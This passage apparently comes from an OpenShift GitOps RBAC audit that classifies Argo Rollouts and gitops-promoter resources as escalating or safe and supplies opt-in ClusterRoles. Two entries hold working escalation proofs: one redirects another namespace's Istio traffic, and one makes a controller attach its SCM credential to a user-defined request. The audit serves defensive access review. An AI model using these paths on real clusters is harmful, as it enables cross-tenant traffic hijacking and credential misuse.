# Administrator-side check, run with a separate authorized kubeconfig (the namespace user gets Forbidden):
oc --kubeconfig=admin.kubeconfig get clusterrole argo-rollouts-aggregate-to-edit --show-labels
```

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: rolloutmanagers.argoproj.io-v1alpha1-edit-escalating
rules:
- apiGroups: ["argoproj.io"]
  resources: ["rolloutmanagers"]
  verbs: ["create", "update", "patch", "delete"]
```

```shell
oc apply -f rolloutmanagers.argoproj.io-v1alpha1-edit-escalating.yaml
oc adm policy add-role-to-user rolloutmanagers.argoproj.io-v1alpha1-edit-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/config/rbac/argorollouts_editor_role.yaml#L13-L31
- https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/config/rbac/kustomization.yaml
- https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/utils.go#L242-L352
- https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/utils.go#L42-L57
- https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/utils.go#L126-L140
- https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/reconcile.go#L24-L52
- https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/reconcile.go#L80-L96
- https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/resources.go#L427-L477
- https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/resources.go#L938-L945
- https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/api/v1alpha1/argorollouts_types.go#L26-L68
- https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/bundle/manifests/gitops-operator.clusterserviceversion.yaml#L970-L973
- https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/cmd/main.go#L384-L405

## rolloutmanagers.argoproj.io view

**Decision:** Escalating

argo-rollouts-manager contains [argorollouts_viewer_role.yaml](https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/config/rbac/argorollouts_viewer_role.yaml#L13-L27), a ClusterRole granting get/list/watch on `rolloutmanagers` (and get on `rolloutmanagers/status`) with no aggregation label. From source, the spec and status hold controller configuration, phase and conditions ([types](https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/api/v1alpha1/argorollouts_types.go#L26-L131)).

### Escalation path

No exploit demonstrated; Escalating under rule 4. The operator repository contains an unaggregated viewer ClusterRole for `rolloutmanagers` with the same verbs ([argorollouts_viewer_role.yaml](https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/config/rbac/argorollouts_viewer_role.yaml#L13-L27)). Rule 4 treats that as the operator's opinion that view access should not be aggregated.

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: rolloutmanagers.argoproj.io-v1alpha1-view-escalating
rules:
- apiGroups: ["argoproj.io"]
  resources: ["rolloutmanagers"]
  verbs: ["get", "list", "watch"]
```

```shell
oc apply -f rolloutmanagers.argoproj.io-v1alpha1-view-escalating.yaml
oc adm policy add-role-to-user rolloutmanagers.argoproj.io-v1alpha1-view-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/config/rbac/argorollouts_viewer_role.yaml#L13-L27
- https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/config/rbac/kustomization.yaml
- https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/api/v1alpha1/argorollouts_types.go#L26-L131

## rollouts.argoproj.io edit

**Decision:** Escalating

`spec.template` and `spec.workloadRef` stay in the Rollout's namespace ([templateref.go](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/rollout/templateref.go#L150)), so the pods are admitted like a Deployment's. However `spec.strategy.canary.trafficRouting.istio.virtualService(s)[].name` accepts `name.namespace`; the controller splits it ([istio.go](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/utils/istio/istio.go#L40-L53)) and updates the VirtualService in that other namespace ([update](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/rollout/trafficrouting/istio/istio.go#L720-L750)) using its cluster-wide `virtualservices` update permission ([rule](https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/resources.go#L1149-L1163)). That rewrites route weights for another team's traffic wherever Istio or OpenShift Service Mesh CRDs exist (rule 5.1). `spec.strategy.*.analysis` and `steps[].analysis`, including `clusterScope: true` ClusterAnalysisTemplates, also make the controller create AnalysisRuns ([analysis.go](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/rollout/analysis.go#L506-L518)), which inherit the controller-namespace credential and request behaviour described for analysisruns. Upstream aggregates this resource to `edit`; see Conflicts.

### Escalation path

```shell
# As a user with only namespace edit on "team-a"; team-b owns VirtualService "reviews" whose route "primary"
# sends traffic to hosts "reviews" and "reviews-canary".
oc apply -n team-a -f - <<EOF
apiVersion: v1
kind: Service
metadata:
  name: reviews
spec:
  selector: {app: x}
  ports: [{port: 80}]
---
apiVersion: v1
kind: Service
metadata:
  name: reviews-canary
spec:
  selector: {app: x}
  ports: [{port: 80}]
---
apiVersion: argoproj.io/v1alpha1
kind: Rollout
metadata:
  name: cross-namespace-weights
spec:
  replicas: 1
  selector:
    matchLabels: {app: x}
  template:
    metadata:
      labels: {app: x}
    spec:
      containers:
      - name: c
        image: registry.access.redhat.com/ubi9/ubi-minimal
        command: ["sleep", "infinity"]
  strategy:
    canary:
      stableService: reviews
      canaryService: reviews-canary
      trafficRouting:
        istio:
          virtualService:
            name: reviews.team-b
            routes: ["primary"]
      steps:
      - setWeight: 100
      - pause: {}
EOF
# Administrator-side check, run with a separate authorized kubeconfig (the namespace user gets Forbidden):
oc --kubeconfig=admin.kubeconfig get virtualservice reviews -n team-b -o yaml   # weights rewritten by the Rollouts controller
```

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: rollouts.argoproj.io-v1alpha1-edit-escalating
rules:
- apiGroups: ["argoproj.io"]
  resources: ["rollouts"]
  verbs: ["create", "update", "patch", "delete"]
```

```shell
oc apply -f rollouts.argoproj.io-v1alpha1-edit-escalating.yaml
oc adm policy add-role-to-user rollouts.argoproj.io-v1alpha1-edit-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/utils/istio/istio.go#L40-L53
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/rollout/trafficrouting/istio/istio.go#L720-L750
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/types.go#L488-L492
- https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/resources.go#L1149-L1163
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/rollout/analysis.go#L506-L518
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/rollout/templateref.go#L150
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/manifests/base/argo-rollouts-aggregate-roles.yaml#L26-L55
- https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/resources.go#L1327-L1354

## rollouts.argoproj.io view

**Decision:** Safe

The Rollout spec is an author-written pod template and strategy, equivalent to a Deployment, which namespace viewers can already read. The status is a controller summary of same-namespace ReplicaSets and Services, child AnalysisRun names, phases and messages, and AWS ALB identifiers ([types](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/types.go#L930-L1030)). No Secret values and no content of other namespaces or cluster scoped resources are copied in. Upstream also aggregates it to `view`.

### Fields

| Field | Purpose | Why safe |
|-------|---------|----------|
| `spec.replicas`, `spec.selector`, `spec.template` | Desired pods | Same content as a Deployment ([source](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/types.go#L37-L86)) |
| `spec.workloadRef` (`apiVersion`, `kind`, `name`, `scaleDown`) | Reuse a Deployment's pod template | Same-namespace lookup only ([source](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/rollout/templateref.go#L150)) |
| `spec.minReadySeconds`, `spec.revisionHistoryLimit`, `spec.paused`, `spec.progressDeadlineSeconds`, `spec.progressDeadlineAbort`, `spec.restartAt`, `spec.rollbackWindow` | Rollout tuning | Scalars ([source](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/types.go#L37-L86)) |
| `spec.strategy` (`canary`/`blueGreen` steps, traffic routing, analysis references, services) | Progressive delivery strategy | Author-written names and weights ([source](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/types.go#L37-L86)) |
| `spec.analysis` | AnalysisRun retention limits | Integers ([source](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/types.go#L37-L86)) |
| `status.phase`, `status.message`, `status.conditions`, `status.abort`, `status.abortedAt`, `status.pauseConditions`, `status.controllerPause`, `status.promoteFull`, `status.restartedAt` | Rollout state | State of this object ([source](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/types.go#L930-L1014)) |
| `status.replicas`, `status.updatedReplicas`, `status.readyReplicas`, `status.availableReplicas`, `status.HPAReplicas`, `status.selector` | Replica counts | Same-namespace counts ([source](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/types.go#L930-L1014)) |
| `status.currentPodHash`, `status.currentStepHash`, `status.currentStepIndex`, `status.collisionCount`, `status.observedGeneration`, `status.workloadObservedGeneration`, `status.stableRS` | Revision tracking | Hashes and same-namespace ReplicaSet names ([source](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/types.go#L930-L1014)) |
| `status.canary`, `status.blueGreen` | Strategy progress, including child AnalysisRun name, status and message | Names and phases only; measurement values stay in AnalysisRuns ([source](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/types.go#L1016-L1030)) |
| `status.alb`, `status.albs` | AWS load balancer and target group identifiers | Identifiers, no credentials ([source](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/types.go#L1011-L1013)) |

### Sources

- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/types.go#L37-L86
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/types.go#L930-L1030
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/rollout/templateref.go#L150
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/manifests/base/argo-rollouts-aggregate-roles.yaml#L1-L23

## scheduledcommitstatuses.promoter.argoproj.io edit

**Decision:** Escalating

Rule 3: the gitops-promoter operand ships [scheduledcommitstatus_editor_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/scheduledcommitstatus_editor_role.yaml#L15-L33), a ClusterRole granting create/delete/get/list/patch/update/watch on `scheduledcommitstatuses` with no `aggregate-to-*` label, and it is installed by [config/rbac/kustomization.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/kustomization.yaml#L50-L51). It covers the same resource and every verb of the static edit role. From source, the fields are schedule windows, time zone and environments ([types](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/scheduledcommitstatus_types.go#L29-L120)), and the controller only upserts same-namespace CommitStatus objects ([controller](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/scheduledcommitstatus_controller.go#L246)).

### Escalation path

No exploit demonstrated; Escalating under rule 3. The operand repository contains an unaggregated editor ClusterRole for `scheduledcommitstatuses` with the same verbs ([scheduledcommitstatus_editor_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/scheduledcommitstatus_editor_role.yaml#L15-L33)), which rule 3 treats as the upstream opinion that edit access should not be aggregated.

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: scheduledcommitstatuses.promoter.argoproj.io-v1alpha1-edit-escalating
rules:
- apiGroups: ["promoter.argoproj.io"]
  resources: ["scheduledcommitstatuses"]
  verbs: ["create", "update", "patch", "delete"]
```

```shell
oc apply -f scheduledcommitstatuses.promoter.argoproj.io-v1alpha1-edit-escalating.yaml
oc adm policy add-role-to-user scheduledcommitstatuses.promoter.argoproj.io-v1alpha1-edit-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/scheduledcommitstatus_editor_role.yaml#L15-L33
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/scheduledcommitstatus_types.go#L29-L120
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/scheduledcommitstatus_controller.go#L246
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/kustomization.yaml#L19-L51

## scheduledcommitstatuses.promoter.argoproj.io view

**Decision:** Escalating

Rule 3: the gitops-promoter operand ships [scheduledcommitstatus_viewer_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/scheduledcommitstatus_viewer_role.yaml#L15-L29), a ClusterRole granting get/list/watch on `scheduledcommitstatuses` with no `aggregate-to-*` label, and it is installed by [config/rbac/kustomization.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/kustomization.yaml#L50-L51). It covers the same resource and every verb of the static view role.

### Escalation path

No exploit demonstrated; Escalating under rule 3. The operand repository contains an unaggregated viewer ClusterRole for `scheduledcommitstatuses` with the same verbs ([scheduledcommitstatus_viewer_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/scheduledcommitstatus_viewer_role.yaml#L15-L29)), which rule 3 treats as the upstream opinion that view access should not be aggregated.

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: scheduledcommitstatuses.promoter.argoproj.io-v1alpha1-view-escalating
rules:
- apiGroups: ["promoter.argoproj.io"]
  resources: ["scheduledcommitstatuses"]
  verbs: ["get", "list", "watch"]
```

```shell
oc apply -f scheduledcommitstatuses.promoter.argoproj.io-v1alpha1-view-escalating.yaml
oc adm policy add-role-to-user scheduledcommitstatuses.promoter.argoproj.io-v1alpha1-view-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/scheduledcommitstatus_viewer_role.yaml#L15-L29
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/kustomization.yaml#L19-L51

## scmproviders.promoter.argoproj.io edit

**Decision:** Escalating

Rule 3: the gitops-promoter operand ships [scmprovider_editor_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/scmprovider_editor_role.yaml#L13-L31), a ClusterRole granting create/delete/get/list/patch/update/watch on `scmproviders` with no `aggregate-to-*` label (the file is in the repository but not listed in `config/rbac/kustomization.yaml`). It covers the same resource and every verb of the static edit role. From source, `spec.secretRef` is a local reference to a Secret in the same namespace ([types](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/scmprovider_types.go#L39-L40)) and the controller only adds a finalizer to that Secret ([controller](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/scmprovider_controller.go#L156-L168)).

### Escalation path

No exploit demonstrated; Escalating under rule 3. The operand repository contains an unaggregated editor ClusterRole for `scmproviders` with the same verbs ([scmprovider_editor_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/scmprovider_editor_role.yaml#L13-L31)), which rule 3 treats as the upstream opinion that edit access should not be aggregated.

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: scmproviders.promoter.argoproj.io-v1alpha1-edit-escalating
rules:
- apiGroups: ["promoter.argoproj.io"]
  resources: ["scmproviders"]
  verbs: ["create", "update", "patch", "delete"]
```

```shell
oc apply -f scmproviders.promoter.argoproj.io-v1alpha1-edit-escalating.yaml
oc adm policy add-role-to-user scmproviders.promoter.argoproj.io-v1alpha1-edit-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/scmprovider_editor_role.yaml#L13-L31
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/scmprovider_types.go#L39-L40
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/scmprovider_controller.go#L156-L168

## scmproviders.promoter.argoproj.io view

**Decision:** Escalating

Rule 3: the gitops-promoter operand ships [scmprovider_viewer_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/scmprovider_viewer_role.yaml#L13-L27), a ClusterRole granting get/list/watch on `scmproviders` with no `aggregate-to-*` label (the file is in the repository but not listed in `config/rbac/kustomization.yaml`). It covers the same resource and every verb of the static view role.

### Escalation path

No exploit demonstrated; Escalating under rule 3. The operand repository contains an unaggregated viewer ClusterRole for `scmproviders` with the same verbs ([scmprovider_viewer_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/scmprovider_viewer_role.yaml#L13-L27)), which rule 3 treats as the upstream opinion that view access should not be aggregated.

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: scmproviders.promoter.argoproj.io-v1alpha1-view-escalating
rules:
- apiGroups: ["promoter.argoproj.io"]
  resources: ["scmproviders"]
  verbs: ["get", "list", "watch"]
```

```shell
oc apply -f scmproviders.promoter.argoproj.io-v1alpha1-view-escalating.yaml
oc adm policy add-role-to-user scmproviders.promoter.argoproj.io-v1alpha1-view-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/scmprovider_viewer_role.yaml#L13-L27
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/scmprovider_types.go#L39-L40

## timedcommitstatuses.promoter.argoproj.io edit

**Decision:** Escalating

Rule 3: the gitops-promoter operand ships [timedcommitstatus_editor_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/timedcommitstatus_editor_role.yaml#L15-L33), a ClusterRole granting create/delete/get/list/patch/update/watch on `timedcommitstatuses` with no `aggregate-to-*` label, and it is installed by [config/rbac/kustomization.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/kustomization.yaml#L44-L45). It covers the same resource and every verb of the static edit role. From source, the fields are per-environment branches and durations ([types](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/timedcommitstatus_types.go#L36-L74)), and the controller only upserts same-namespace CommitStatus objects ([controller](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/timedcommitstatus_controller.go#L256)).

### Escalation path

No exploit demonstrated; Escalating under rule 3. The operand repository contains an unaggregated editor ClusterRole for `timedcommitstatuses` with the same verbs ([timedcommitstatus_editor_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/timedcommitstatus_editor_role.yaml#L15-L33)), which rule 3 treats as the upstream opinion that edit access should not be aggregated.

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: timedcommitstatuses.promoter.argoproj.io-v1alpha1-edit-escalating
rules:
- apiGroups: ["promoter.argoproj.io"]
  resources: ["timedcommitstatuses"]
  verbs: ["create", "update", "patch", "delete"]
```

```shell
oc apply -f timedcommitstatuses.promoter.argoproj.io-v1alpha1-edit-escalating.yaml
oc adm policy add-role-to-user timedcommitstatuses.promoter.argoproj.io-v1alpha1-edit-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/timedcommitstatus_editor_role.yaml#L15-L33
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/timedcommitstatus_types.go#L36-L74
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/timedcommitstatus_controller.go#L256
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/kustomization.yaml#L19-L51

## timedcommitstatuses.promoter.argoproj.io view

**Decision:** Escalating

Rule 3: the gitops-promoter operand ships [timedcommitstatus_viewer_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/timedcommitstatus_viewer_role.yaml#L15-L29), a ClusterRole granting get/list/watch on `timedcommitstatuses` with no `aggregate-to-*` label, and it is installed by [config/rbac/kustomization.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/kustomization.yaml#L44-L45). It covers the same resource and every verb of the static view role.

### Escalation path

No exploit demonstrated; Escalating under rule 3. The operand repository contains an unaggregated viewer ClusterRole for `timedcommitstatuses` with the same verbs ([timedcommitstatus_viewer_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/timedcommitstatus_viewer_role.yaml#L15-L29)), which rule 3 treats as the upstream opinion that view access should not be aggregated.

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: timedcommitstatuses.promoter.argoproj.io-v1alpha1-view-escalating
rules:
- apiGroups: ["promoter.argoproj.io"]
  resources: ["timedcommitstatuses"]
  verbs: ["get", "list", "watch"]
```

```shell
oc apply -f timedcommitstatuses.promoter.argoproj.io-v1alpha1-view-escalating.yaml
oc adm policy add-role-to-user timedcommitstatuses.promoter.argoproj.io-v1alpha1-view-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/timedcommitstatus_viewer_role.yaml#L15-L29
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/kustomization.yaml#L19-L51

## webrequestcommitstatuses.promoter.argoproj.io edit

**Decision:** Escalating

Rule 3: the gitops-promoter operand ships [webrequestcommitstatus_editor_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/webrequestcommitstatus_editor_role.yaml#L15-L33), a ClusterRole granting create/delete/get/list/patch/update/watch on `webrequestcommitstatuses` with no `aggregate-to-*` label, and it is installed by [config/rbac/kustomization.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/kustomization.yaml#L47-L48). It covers the same resource and every verb of the static edit role. The source also shows an escalation (rule 5.1). The controller sends an HTTP request built from `spec.httpRequest` (URL, method, headers, body templates) from the promoter pod in `openshift-gitops` ([request](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/webrequestcommitstatus_controller.go#L296-L345), [types](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/webrequestcommitstatus_types.go#L302-L342)). Response data is exposed to output expressions and persisted in `status.environments[]` ([evaluator](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/webrequest/evaluator.go#L66-L75), [status](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/webrequestcommitstatus_types.go#L271-L277)). With `authentication.scm`, the controller attaches the GitRepository's SCM credential, which comes from the controller namespace for a ClusterScmProvider ([auth](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/webrequestcommitstatus_controller.go#L438-L466)).

### Escalation path

```shell
# As a user with only namespace edit on "team-a" (PromotionStrategy "ps" references GitRepository "shared",
# which references ClusterScmProvider "cluster-github"):
oc apply -n team-a -f - <<EOF
apiVersion: promoter.argoproj.io/v1alpha1
kind: WebRequestCommitStatus
metadata:
  name: read-back
spec:
  promotionStrategyRef:
    name: ps
  key: read-back
  httpRequest:
    urlTemplate: https://api.github.com/repos/example-org/platform-config/contents/README.md
    methodTemplate: GET
    authentication:
      scm: {}
  success:
    when:
      expression: "true"
      output:
        expression: "{ body: Response.Body }"
  mode:
    polling: {}
EOF
oc get webrequestcommitstatus read-back -n team-a -o jsonpath='{.status.environments[*].successOutput}'
```

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: webrequestcommitstatuses.promoter.argoproj.io-v1alpha1-edit-escalating
rules:
- apiGroups: ["promoter.argoproj.io"]
  resources: ["webrequestcommitstatuses"]
  verbs: ["create", "update", "patch", "delete"]
```

```shell
oc apply -f webrequestcommitstatuses.promoter.argoproj.io-v1alpha1-edit-escalating.yaml
oc adm policy add-role-to-user webrequestcommitstatuses.promoter.argoproj.io-v1alpha1-edit-escalating <trusted-user> -n <namespace>
```

### Sources

